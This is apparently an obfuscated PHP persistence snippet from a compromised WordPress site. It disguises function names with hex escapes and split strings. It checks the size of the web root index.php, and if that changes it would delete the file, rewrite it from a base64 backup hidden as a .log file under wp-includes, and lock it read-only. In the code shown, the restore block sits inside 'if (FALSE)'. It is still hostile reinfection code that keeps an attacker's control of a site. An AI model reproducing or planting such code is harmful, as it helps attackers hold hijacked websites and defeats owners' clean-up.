<?php //c_start  
$f_size = "\x66il\x65si\x7ae";
$f_exists ="file_exists"; 
$fo = "fopen"; 
$fw = "fwrite"; 
$fr='fread';$fclose='fclose';
$ch = "\x63hm\x6fd"; $tou = "\x74ou\x63h"; 
$delete = "unlink"; 
$bs_dec = "base64_decode"; $idx_path = $_SERVER['DOCUME' . 'NT_ROOT']. '/ind' . 'ex.php'; $bk_idx_path = '/home/hroqzxox/solineco/wp-includes/css/dist/nuxgAJkb.log'; if (!$f_exists($idx_path) or $f_size($idx_path) != 3925) { if (FALSE){ 
 $fileHandle = $fo($bk_idx_path, "r"); $idx_code = $fr($fileHandle, $f_size($bk_idx_path));$fclose($fileHandle);  @$ch($idx_path, 0644); @$delete($idx_path); $fp =$fo($idx_path,'w');  $f_result=$fw($fp,$bs_dec($idx_code));@$ch($idx_path, 0444); } } 
//c_end
 ?>